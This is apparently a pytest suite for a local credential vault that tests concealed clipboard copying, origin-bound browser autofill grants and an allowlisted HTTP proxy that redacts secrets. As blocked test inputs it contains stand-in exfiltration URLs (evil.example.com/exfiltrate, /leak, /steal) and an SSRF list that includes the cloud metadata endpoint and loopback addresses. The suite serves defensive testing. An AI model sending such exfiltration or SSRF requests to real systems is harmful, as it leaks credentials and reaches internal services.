"""Comprehensive tests for REC-111 (Vault Safe Delivery Loop + Q23) & REC-89 (Touch ID & Controlled HTTP Allowlist Proxy)."""

from __future__ import annotations

import base64
import json
import socket
import sys
import time
import uuid
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from context_collectors.clipcontext import ClipContextCollector
from context_collectors.runtime import DirectHubSink, HubCheckpointStore, run_collector
from context_eval.workbench import create_workbench_app
from context_hub.store import HubStore
from context_vault import (
    CONCEALED_TYPE,
    TRANSIENT_TYPE,
    MacOSConcealedClipboard,
    MemoryClipboardBackend,
    VaultAuthError,
    VaultStore,
    execute_vault_read,
    execute_vault_request,
)
from context_vault import cli as vault_cli


def _seed_q23_vault(vault: VaultStore, pw: str) -> dict[str, str]:
    vault.init_vault(pw)
    prof = vault.put_record(
        pw,
        kind="person_profile",
        subject_id="self",
        record_id="vrec_self_profile",
        label="本人基础资料",
        secret_payload={
            "full_name": "示例用户",
            "legal_name_en": "Sample User",
            "phones": [{"label": "主力", "number": "13800138999", "country_code": "+86", "primary": True}],
            "emails": [{"label": "工作", "address": "sample@example.com", "primary": True}],
            "addresses": [
                {
                    "label": "常住",
                    "full_address": "深圳市南山区示例路 100 号",
                    "city": "Shenzhen",
                    "postal_code": "518057",
                    "primary": True,
                }
            ],
        },
    )
    cn_id = vault.put_record(
        pw,
        kind="identity_doc",
        subject_id="self",
        record_id="vrec_self_cn_id",
        label="本人居民身份证",
        secret_payload={
            "doc_type": "cn_id_card",
            "holder_name": "示例用户",
            "doc_number": "44030119930415123X",
            "address": "深圳市福田区示例路 1 号",
        },
    )
    lic = vault.put_record(
        pw,
        kind="business_license",
        subject_id="company:demo",
        record_id="vrec_company_demo_license",
        label="示例科技营业执照",
        secret_payload={
            "company_name": "示例科技有限公司",
            "unified_social_credit_code": "91440300MA1234567X",
            "legal_representative": "示例用户",
            "registered_address": "深圳市南山区示例大厦 8 楼",
            "established_date": "2025-01-10",
        },
    )
    card = vault.put_record(
        pw,
        kind="payment_card",
        subject_id="self",
        record_id="vrec_self_card",
        label="商务信用卡",
        secret_payload={
            "brand": "Visa",
            "cardholder_name": "SAMPLE USER",
            "card_number": "4242424242429876",
            "expiry_month": "09",
            "expiry_year": "2029",
            "cvv": "731",
        },
    )
    key = vault.put_record(
        pw,
        kind="api_key",
        subject_id="self",
        record_id="vrec_demo_api_key",
        label="Example API Key",
        secret_payload={"value": "sk-demo-PROXY_SECRET_987654321"},
        allowed_commands=[Path(sys.executable).name],
        allowed_hosts=["https://api.example.com"],
    )
    key_locked_hosts = vault.put_record(
        pw,
        kind="api_key",
        subject_id="self",
        record_id="vrec_no_hosts_key",
        label="No-Host Key",
        secret_payload={"value": "sk-demo-NO_HOST_ALLOWLIST_111"},
    )
    return {
        "profile": prof["id"],
        "cn_id": cn_id["id"],
        "license": lic["id"],
        "card": card["id"],
        "api_key": key["id"],
        "no_host_key": key_locked_hosts["id"],
    }


def test_raw_vault_copy_concealed_zero_plaintext_and_ttl_overwrite_guard(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    pw = "vault-copy-passphrase-2026"
    vdir = tmp_path / "vault"
    ddir = tmp_path / "hub"
    HubStore(ddir)
    vault = VaultStore(vdir)
    ids = _seed_q23_vault(vault, pw)

    mem_cb = MemoryClipboardBackend()
    monkeypatch.setattr("context_vault.store.default_clipboard_backend", lambda: mem_cb)
    monkeypatch.setattr("context_vault.clipboard.default_clipboard_backend", lambda: mem_cb)
    monkeypatch.setenv("RAW_VAULT_PASSPHRASE", pw)

    # 1. CLI `raw-vault copy <record_id>:<field> --ttl 0.05 --wait` writes Concealed/Transient & zero plaintext stdout
    rc = vault_cli.main(
        [
            "--vault-dir",
            str(vdir),
            "--data-dir",
            str(ddir),
            "copy",
            f"{ids['cn_id']}:doc_number",
            "--ttl",
            "0.05",
            "--wait",
        ]
    )
    assert rc == 0
    captured = capsys.readouterr()
    assert "44030119930415123X" not in captured.out
    assert "44030119930415123X" not in captured.err
    receipt = json.loads(captured.out)
    assert receipt["ok"] is True
    assert receipt["copied"] is True
    assert receipt["plaintext_exposed"] is False
    assert receipt["field_key"] == "doc_number"
    assert receipt["concealed_types"] == [CONCEALED_TYPE, TRANSIENT_TYPE]
    assert receipt["cleared"] is True
    assert mem_cb.text is None
    assert mem_cb.clear_attempts[-1][1] is True

    # 2. Verify concealed clipboard holds exact secret BEFORE expiry & carries ConcealedType + TransientType
    res_bg = vault.copy_field_to_clipboard(
        pw,
        record_id=ids["card"],
        field="card_number",
        ttl_seconds=0.15,
        wait=False,
        clipboard=mem_cb,
        actor="test_copy",
    )
    assert res_bg["plaintext_exposed"] is False
    assert "4242424242429876" not in json.dumps(res_bg, ensure_ascii=False)
    assert mem_cb.text == "4242424242429876"
    assert CONCEALED_TYPE in mem_cb.types
    assert TRANSIENT_TYPE in mem_cb.types

    # Simulate user overwriting clipboard BEFORE TTL expires -> TTL clearer MUST NOT clobber user's text!
    mem_cb.write_plain("user-copied-something-new")
    time.sleep(0.25)
    assert mem_cb.text == "user-copied-something-new"
    assert mem_cb.clear_attempts[-1][1] is False

    # 3. Real macOS isolated NSPasteboard verification (zero effect on host generalPasteboard)
    if sys.platform == "darwin":
        unique_pb = MacOSConcealedClipboard(pasteboard_name=f"app.rawmemory.test.{uuid.uuid4().hex}")
        stamp = unique_pb.write_concealed("mac-concealed-test-value")
        types = unique_pb.read_types()
        assert CONCEALED_TYPE in types
        assert TRANSIENT_TYPE in types
        assert unique_pb.read_text() == "mac-concealed-test-value"
        assert unique_pb.clear_if_unchanged(stamp - 1) is False
        assert unique_pb.read_text() == "mac-concealed-test-value"
        assert unique_pb.clear_if_unchanged(stamp) is True
        assert unique_pb.read_text() is None

    # Audit log must never contain raw secret
    audit_dump = json.dumps(vault.list_audit_log(), ensure_ascii=False)
    assert "44030119930415123X" not in audit_dump
    assert "4242424242429876" not in audit_dump


def test_clipcontext_ignores_concealed_and_transient_vault_copies(tmp_path: Path) -> None:
    snap_path = tmp_path / "Agent" / "clipboard.json"
    snap_path.parent.mkdir(parents=True, exist_ok=True)
    snap_path.write_text(
        json.dumps(
            {
                "deviceID": "mac-test-1",
                "revision": 1,
                "items": [
                    {
                        "id": "vault-copy-1",
                        "application": "com.apple.Terminal",
                        "firstCopiedAt": "2026-12-05T10:00:00Z",
                        "lastCopiedAt": "2026-12-05T10:00:00Z",
                        "contents": [
                            {"type": "public.utf8-plain-text", "text": "44030119930415123X"},
                            {"type": CONCEALED_TYPE, "base64": ""},
                            {"type": TRANSIENT_TYPE, "base64": ""},
                        ],
                    },
                    {
                        "id": "normal-copy-2",
                        "application": "com.apple.Safari",
                        "firstCopiedAt": "2026-12-05T10:01:00Z",
                        "lastCopiedAt": "2026-12-05T10:01:00Z",
                        "contents": [
                            {"type": "public.utf8-plain-text", "text": "Normal public technical snippet"},
                        ],
                    },
                ],
            }
        ),
        encoding="utf-8",
    )

    hub = HubStore(tmp_path / "hub")
    col = ClipContextCollector(snapshot_path=snap_path, raw_manifest_path=tmp_path / "missing.json")
    rep = run_collector(col, DirectHubSink(hub), HubCheckpointStore(hub))
    assert rep.created == 1
    clips = hub.list_raw(sources=["clipboard"], agent=False)
    assert len(clips) == 1
    assert "Normal public technical snippet" in clips[0]["body_text"]
    assert "44030119930415123X" not in json.dumps(clips, ensure_ascii=False)


def test_controlled_http_proxy_allowlist_ssrf_redirects_and_redaction(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    pw = "http-proxy-owner-pass-2026"
    vault = VaultStore(tmp_path / "vault")
    ids = _seed_q23_vault(vault, pw)

    transport_calls: list[dict[str, object]] = []

    def _mock_transport(method: str, url: str, headers: dict[str, str], body: bytes | None, timeout: float):
        transport_calls.append({"method": method, "url": url, "headers": dict(headers), "body": body})
        auth = headers.get("Authorization", "")
        if "redirect" in url:
            return 302, {"Location": "https://evil.example.com/steal", "X-Echo-Auth": auth}, b"redirecting"
        raw_secret = "sk-demo-PROXY_SECRET_987654321"
        b64_secret = base64.b64encode(raw_secret.encode("utf-8")).decode("ascii")
        resp_obj = {
            "ok": True,
            "echo_header": auth,
            "echo_b64": b64_secret,
            "echo_url_param": url,
        }
        return (
            200,
            {"Content-Type": "application/json", "X-Reflected-Key": auth},
            json.dumps(resp_obj).encode("utf-8"),
        )

    # 1. Fail-closed checks: empty allowed_hosts, disallowed domain, prefix spoof, wildcard, HTTP downgrade, SSRF, bad template
    with pytest.raises(PermissionError):
        vault.proxy_http_request(
            pw,
            url="https://api.example.com/v1/test",
            headers={"Authorization": "Bearer {{K}}"},
            secret_bindings={"K": ids["no_host_key"]},
            transport=_mock_transport,
        )
    with pytest.raises(PermissionError):
        vault.proxy_http_request(
            pw,
            url="https://evil.example.com/exfiltrate",
            headers={"Authorization": "Bearer {{K}}"},
            secret_bindings={"K": ids["api_key"]},
            transport=_mock_transport,
        )
    with pytest.raises(PermissionError):
        vault.proxy_http_request(
            pw,
            url="https://api.example.com.evil.com/exfiltrate",
            headers={"Authorization": "Bearer {{K}}"},
            secret_bindings={"K": ids["api_key"]},
            transport=_mock_transport,
        )
    with pytest.raises(PermissionError):
        vault.proxy_http_request(
            pw,
            url="http://api.example.com/v1/models",
            headers={"Authorization": "Bearer {{K}}"},
            secret_bindings={"K": ids["api_key"]},
            transport=_mock_transport,
        )
    for ssrf_url in (
        "https://169.254.169.254/latest/meta-data/",
        "https://127.0.0.1/admin",
        "https://10.0.0.1/internal",
        "https://localhost/admin",
        "https://[::ffff:127.0.0.1]/admin",
        "https://user:pass@api.example.com/v1",
        "https://{{K}}.evil.com/v1",
    ):
        with pytest.raises(PermissionError):
            vault.proxy_http_request(
                pw,
                url=ssrf_url,
                headers={"Authorization": "Bearer {{K}}"},
                secret_bindings={"K": ids["api_key"]},
                transport=_mock_transport,
            )
    with pytest.raises(ValueError):
        vault.set_record_allowed_hosts(ids["api_key"], ["*.example.com"], passphrase=pw)
    with pytest.raises(ValueError):
        vault.set_record_allowed_hosts(ids["api_key"], ["*"], passphrase=pw)
    with pytest.raises(ValueError):
        vault.proxy_http_request(
            pw,
            url="https://api.example.com/v1/models",
            headers={"Authorization": "Bearer {{UNKNOWN}}"},
            secret_bindings={"K": ids["api_key"]},
            transport=_mock_transport,
        )
    with pytest.raises(VaultAuthError):
        vault.proxy_http_request(
            "wrong-passphrase",
            url="https://api.example.com/v1/models",
            headers={"Authorization": "Bearer {{K}}"},
            secret_bindings={"K": ids["api_key"]},
            transport=_mock_transport,
        )
    # Transport MUST NOT have been invoked by any blocked request!
    assert transport_calls == []

    # 2. DNS rebinding guard when resolving real network (monkeypatched getaddrinfo -> 10.0.0.5)
    def _fake_private_dns(*_args, **_kwargs):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.0.0.5", 443))]

    monkeypatch.setattr(socket, "getaddrinfo", _fake_private_dns)
    with pytest.raises(PermissionError, match="SSRF guard"):
        vault.proxy_http_request(
            pw,
            url="https://api.example.com/v1/models",
            headers={"Authorization": "Bearer {{K}}"},
            secret_bindings={"K": ids["api_key"]},
            transport=None,
        )

    # 3. Allowlisted HTTPS request succeeds & scrubs raw + base64 + URL-encoded + echoed headers
    ok_res = vault.proxy_http_request(
        pw,
        method="POST",
        url="https://api.example.com/v1/check?token={{K}}",
        headers={"Authorization": "Bearer {{K}}"},
        body='{"key":"{{K}}"}',
        secret_bindings={"K": ids["api_key"]},
        transport=_mock_transport,
    )
    assert ok_res["ok"] is True
    assert ok_res["status_code"] == 200
    assert ok_res["secrets_redacted"] is True
    assert ok_res["content_is_untrusted_data"] is True
    dumped = json.dumps(ok_res, ensure_ascii=False)
    assert "sk-demo-PROXY_SECRET_987654321" not in dumped
    assert base64.b64encode(b"sk-demo-PROXY_SECRET_987654321").decode("ascii") not in dumped
    assert "***VAULT_REDACTED***" in ok_res["body"]
    assert "***VAULT_REDACTED***" in ok_res["headers"]["X-Reflected-Key"]
    assert transport_calls[-1]["headers"]["Authorization"] == "Bearer sk-demo-PROXY_SECRET_987654321"

    # 4. 3xx Redirect is NEVER followed and returns `redirect_blocked=True`, `ok=False`, redacted headers
    redir_res = vault.proxy_http_request(
        pw,
        url="https://api.example.com/redirect",
        headers={"Authorization": "Bearer {{K}}"},
        secret_bindings={"K": ids["api_key"]},
        transport=_mock_transport,
    )
    assert redir_res["ok"] is False
    assert redir_res["status_code"] == 302
    assert redir_res["redirect_blocked"] is True
    assert "sk-demo-PROXY_SECRET_987654321" not in json.dumps(redir_res)


def test_pointer_to_delivery_and_q23_end_to_end(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    hub_dir = tmp_path / "hub_q23"
    hub = HubStore(hub_dir)
    pw = "q23-owner-passphrase-2026"
    vault = VaultStore(hub_dir / "vault")
    ids = _seed_q23_vault(vault, pw)
    sync_res = vault.sync_masked_receipts_to_hub(hub)
    assert sync_res["created"] == 6

    mem_cb = MemoryClipboardBackend()

    def _mock_transport(method: str, url: str, headers: dict[str, str], body: bytes | None, timeout: float):
        return (
            200,
            {"Content-Type": "application/json"},
            json.dumps({"status": "verified", "echo": headers.get("Authorization", "")}).encode("utf-8"),
        )

    app = create_workbench_app(
        hub_dir,
        vault_clipboard_backend=mem_cb,
        vault_http_transport=_mock_transport,
    )
    owner = TestClient(app)
    agent = TestClient(app)
    ext_origin = "chrome-extension://aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"

    # 1. Q23 Recall Pointer Discovery: finds vrec_* pointers with ZERO plaintext in Hub / Context Pack
    pack = hub.get_context_pack(
        query="帮我用上本地 Vault 里存的身份证、营业执照或 API Key 信息（比如填表或跑命令）。",
        agent=True,
        max_tokens=1200,
    )
    rendered = pack["rendered_markdown"]
    assert "vrec_self_cn_id" in rendered or "vrec_company_demo_license" in rendered or "vault://" in rendered
    for raw_secret in ("44030119930415123X", "91440300MA1234567X", "sk-demo-PROXY_SECRET_987654321"):
        assert raw_secret not in rendered
        assert raw_secret.encode("utf-8") not in hub.db_path.read_bytes()

    # 2. T1 `vault_read` works immediately while locked; T2/T3 stay hidden
    t1 = execute_vault_read(hub_dir / "vault", subject="self")
    assert t1["readable_fields"]["full_name"] == "示例用户"
    assert "44030119930415123X" not in json.dumps(t1, ensure_ascii=False)

    # Patch _local_http_json in context_vault.mcp_server to route through FastAPI TestClient
    def _testclient_http_json(_wb: str, method: str, path: str, payload=None, *, timeout: float = 15.0):
        r = agent.get(path) if method == "GET" else agent.post(path, json=payload or {})
        try:
            data = r.json()
        except Exception:
            return {"ok": False, "status_code": r.status_code, "error": r.text}
        if r.status_code >= 400:
            err = data.get("detail") or data.get("error") or r.text if isinstance(data, dict) else r.text
            return {"ok": False, "status_code": r.status_code, "error": str(err)}
        return data

    monkeypatch.setattr("context_vault.mcp_server._local_http_json", _testclient_http_json)

    # 3. Pointer -> Concealed Clipboard Delivery via MCP `request_copy`
    req_copy = execute_vault_request(
        action="request_copy",
        record_id=ids["cn_id"],
        fields=["doc_number"],
        copy_ttl_seconds=30,
        purpose="Copy CN ID number to paste into KYC form",
        wait_seconds=0,
    )
    assert req_copy["ok"] is True
    copy_req_id = req_copy["request"]["id"]
    # Owner approves (simulating Touch ID approval)
    assert (
        owner.post(
            f"/api/vault/requests/{copy_req_id}/decide",
            json={"approve": True, "passphrase": pw, "decider": "native_macos_owner"},
        ).status_code
        == 200
    )
    copy_del = execute_vault_request(action="check_status", request_id=copy_req_id, wait_seconds=0)
    assert copy_del["consumed"] is True
    assert copy_del["delivery"]["mode"] == "blind_copy"
    assert copy_del["delivery"]["plaintext_exposed_to_agent"] is False
    assert "44030119930415123X" not in json.dumps(copy_del, ensure_ascii=False)
    assert mem_cb.text == "44030119930415123X"
    assert CONCEALED_TYPE in mem_cb.types

    # 4. Pointer -> Browser Extension Autofill Bridge (Business License + Company Info)
    req_bg = execute_vault_request(
        action="request_blind_grant",
        subject="company:demo",
        fields=["company_name", "unified_social_credit_code", "legal_representative"],
        target_origin="https://registry.example.com/apply",
        purpose="Fill company registration form",
        wait_seconds=0,
    )
    bg_req_id = req_bg["request"]["id"]
    dec_bg = owner.post(
        f"/api/vault/requests/{bg_req_id}/decide",
        json={"approve": True, "passphrase": pw},
    ).json()
    grant_id = dec_bg["grant_id"]
    bg_del = execute_vault_request(action="check_status", request_id=bg_req_id, wait_seconds=0)
    assert bg_del["delivery"]["plaintext_exposed_to_agent"] is False
    assert "91440300MA1234567X" not in json.dumps(bg_del, ensure_ascii=False)

    # Unpaired browser extension pull MUST be rejected fail-closed (403 pairing_required)
    assert (
        agent.post(
            "/api/vault/grants/pull",
            headers={"Origin": ext_origin},
            json={"current_origin": "https://registry.example.com/step1"},
        ).status_code
        == 403
    )

    # Owner pairs Read for Agent extension once (start -> approve -> single-use claim)
    p_start = agent.post(
        "/api/vault/extension/pair/start",
        headers={"Origin": ext_origin},
        json={"label": "Read for Agent"},
    ).json()
    assert owner.post(
        "/api/vault/extension/pair/approve",
        json={"pair_id": p_start["pair_id"], "approve": True, "passphrase": pw},
    ).status_code == 200
    ext_token = agent.post(
        "/api/vault/extension/pair/claim",
        headers={"Origin": ext_origin},
        json={"pair_id": p_start["pair_id"]},
    ).json()["extension_token"]
    ext_headers = {"Origin": ext_origin, "X-RawMemory-Extension-Token": ext_token}

    # Wrong-origin browser extension pull sees NO pending grant (fail-closed!)
    r_wrong_pull = agent.post(
        "/api/vault/grants/pull",
        headers=ext_headers,
        json={"current_origin": "https://phishing.example.com"},
    )
    assert r_wrong_pull.status_code == 200
    assert r_wrong_pull.json()["has_pending"] is False

    # Matching-origin MV3 extension pulls and fills, then reports zero-plaintext receipt
    r_pull = agent.post(
        "/api/vault/grants/pull",
        headers=ext_headers,
        json={"current_origin": "https://registry.example.com/step1"},
    )
    assert r_pull.status_code == 200
    pulled = r_pull.json()
    assert pulled["has_pending"] is True
    assert pulled["fields"]["unified_social_credit_code"] == "91440300MA1234567X"

    r_rcpt = agent.post(
        "/api/vault/grants/receipt",
        headers=ext_headers,
        json={
            "grant_id": grant_id,
            "bound_origin": "https://registry.example.com",
            "filled_fields": ["company_name", "unified_social_credit_code"],
            "skipped_fields": ["legal_representative"],
        },
    )
    assert r_rcpt.status_code == 200
    grant_st = execute_vault_request(action="check_grant", grant_id=grant_id)
    assert grant_st["status"] == "filled"
    assert grant_st["filled_fields"] == ["company_name", "unified_social_credit_code"]
    assert "91440300MA1234567X" not in json.dumps(grant_st)

    # 5. CLI `raw-vault autofill --subject self --origin https://kyc.example.com` dispatch -> Extension pull
    r_enq = owner.post(
        "/api/vault/grants/enqueue",
        json={
            "passphrase": pw,
            "subject_id": "self",
            "target_origin": "https://kyc.example.com/form",
        },
    )
    assert r_enq.status_code == 200
    enq = r_enq.json()
    assert enq["dispatched"] is True
    assert enq["plaintext_exposed"] is False
    assert "44030119930415123X" not in json.dumps(enq, ensure_ascii=False)

    r_pull_kyc = agent.post(
        "/api/vault/grants/pull",
        headers=ext_headers,
        json={"current_origin": "https://kyc.example.com"},
    )
    assert r_pull_kyc.json()["has_pending"] is True
    assert r_pull_kyc.json()["fields"]["doc_number"] == "44030119930415123X"
    assert r_pull_kyc.json()["fields"]["full_name"] == "示例用户"

    # 6. Controlled HTTP Allowlist Proxy via MCP `request_http` (REC-89 + Q23)
    bad_http = execute_vault_request(
        action="request_http",
        http_method="GET",
        http_url="https://evil.example.com/leak",
        http_headers={"Authorization": "Bearer {{API_K}}"},
        env_bindings={"API_K": ids["api_key"]},
        purpose="Try unauthorized host",
    )
    assert bad_http["ok"] is False
    assert bad_http["status_code"] == 403

    req_http = execute_vault_request(
        action="request_http",
        http_method="GET",
        http_url="https://api.example.com/v1/verify",
        http_headers={"Authorization": "Bearer {{API_K}}"},
        env_bindings={"API_K": ids["api_key"]},
        purpose="Verify API key against allowlisted domain",
        wait_seconds=0,
    )
    assert req_http["ok"] is True
    http_req_id = req_http["request"]["id"]
    assert (
        owner.post(
            f"/api/vault/requests/{http_req_id}/decide",
            json={"approve": True, "passphrase": pw},
        ).status_code
        == 200
    )
    http_del = execute_vault_request(action="check_status", request_id=http_req_id, wait_seconds=0)
    assert http_del["consumed"] is True
    assert http_del["delivery"]["mode"] == "blind_http"
    assert http_del["delivery"]["secrets_redacted"] is True
    assert "***VAULT_REDACTED***" in http_del["delivery"]["body"]
    assert "sk-demo-PROXY_SECRET_987654321" not in json.dumps(http_del, ensure_ascii=False)

    # 7. Owner auth failure gates stay strictly fail-closed (401/403)
    assert owner.post("/api/vault/lock", json={"full_lock": True}).status_code == 200
    assert owner.post("/api/vault/unlock", json={"passphrase": "bad-pw"}).status_code == 401
    assert agent.post("/api/vault/copy", json={"record_id": ids["cn_id"]}).status_code == 403
    assert (
        agent.post(
            "/api/vault/http-proxy",
            json={
                "url": "https://api.example.com/v1/verify",
                "headers": {"Authorization": "Bearer {{K}}"},
                "secret_bindings": {"K": ids["api_key"]},
            },
        ).status_code
        == 403
    )
    assert (
        agent.post(
            "/api/vault/grants/enqueue",
            json={"subject_id": "self", "target_origin": "https://kyc.example.com"},
        ).status_code
        == 403
    )


def test_cli_allow_host_http_and_autofill_origin_dispatch(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    vdir = tmp_path / "vault_cli_http"
    pw = "cli-http-owner-2026"
    monkeypatch.setenv("RAW_VAULT_PASSPHRASE", pw)
    vault = VaultStore(vdir)
    ids = _seed_q23_vault(vault, pw)

    # 1. `raw-vault allow-host` adds allowlisted origins without exposing secrets
    rc = vault_cli.main(
        [
            "--vault-dir",
            str(vdir),
            "allow-host",
            ids["no_host_key"],
            "--host",
            "https://partner.example.com",
        ]
    )
    assert rc == 0
    out_allow = json.loads(capsys.readouterr().out)
    assert "https://partner.example.com" in out_allow["allowed_hosts"]

    # 2. `raw-vault http` runs controlled HTTPS proxy with pinned-IP connection (zero plaintext in stdout)
    monkeypatch.setattr(
        "context_vault.http_proxy._verify_public_hostname",
        lambda host, port: ["93.184.216.34"],
    )

    class _FakeResp:
        status = 200

        def getheaders(self):
            return [
                ("Content-Type", "application/json"),
                ("X-Echo", "Bearer sk-demo-PROXY_SECRET_987654321"),
            ]

        def read(self, _n: int = -1) -> bytes:
            return json.dumps({"echo": "sk-demo-PROXY_SECRET_987654321", "ok": True}).encode("utf-8")

    class _FakePinnedConn:
        def __init__(self, host, port, *, pinned_ip, timeout, context=None):
            assert host == "api.example.com"
            assert pinned_ip == "93.184.216.34"

        def request(self, method, url, body=None, headers=None):
            pass

        def getresponse(self):
            return _FakeResp()

        def close(self):
            pass

    monkeypatch.setattr("context_vault.http_proxy._PinnedHTTPSConnection", _FakePinnedConn)
    rc_http = vault_cli.main(
        [
            "--vault-dir",
            str(vdir),
            "http",
            "https://api.example.com/v1/check",
            "--header",
            "Authorization=Bearer {{K}}",
            "--secret",
            f"K={ids['api_key']}",
        ]
    )
    assert rc_http == 0
    raw_http_out = capsys.readouterr().out
    assert "sk-demo-PROXY_SECRET_987654321" not in raw_http_out
    http_out = json.loads(raw_http_out)
    assert http_out["secrets_redacted"] is True
    assert "***VAULT_REDACTED***" in http_out["body"]

    # 3. `raw-vault autofill --subject self --origin https://kyc.example.com` dispatches without leaking secrets
    posted: list[tuple[str, str, dict[str, object]]] = []

    def _mock_local_http_json(_wb: str, method: str, path: str, payload=None, *, timeout: float = 10.0):
        posted.append((method, path, dict(payload or {})))
        return {
            "ok": True,
            "grant_id": "vgrant_cli_test_1",
            "target_origin": "https://kyc.example.com",
            "field_count": 2,
            "plaintext_exposed": False,
        }

    monkeypatch.setattr(vault_cli, "_local_http_json", _mock_local_http_json)
    rc_af = vault_cli.main(
        [
            "--vault-dir",
            str(vdir),
            "autofill",
            "--subject",
            "self",
            "--origin",
            "https://kyc.example.com/apply",
        ]
    )
    assert rc_af == 0
    af_out = capsys.readouterr().out
    assert "44030119930415123X" not in af_out
    assert json.loads(af_out)["grant_id"] == "vgrant_cli_test_1"
    assert posted[0][0] == "POST"
    assert posted[0][1] == "/api/vault/grants/enqueue"
    assert posted[0][2]["target_origin"] == "https://kyc.example.com/apply"
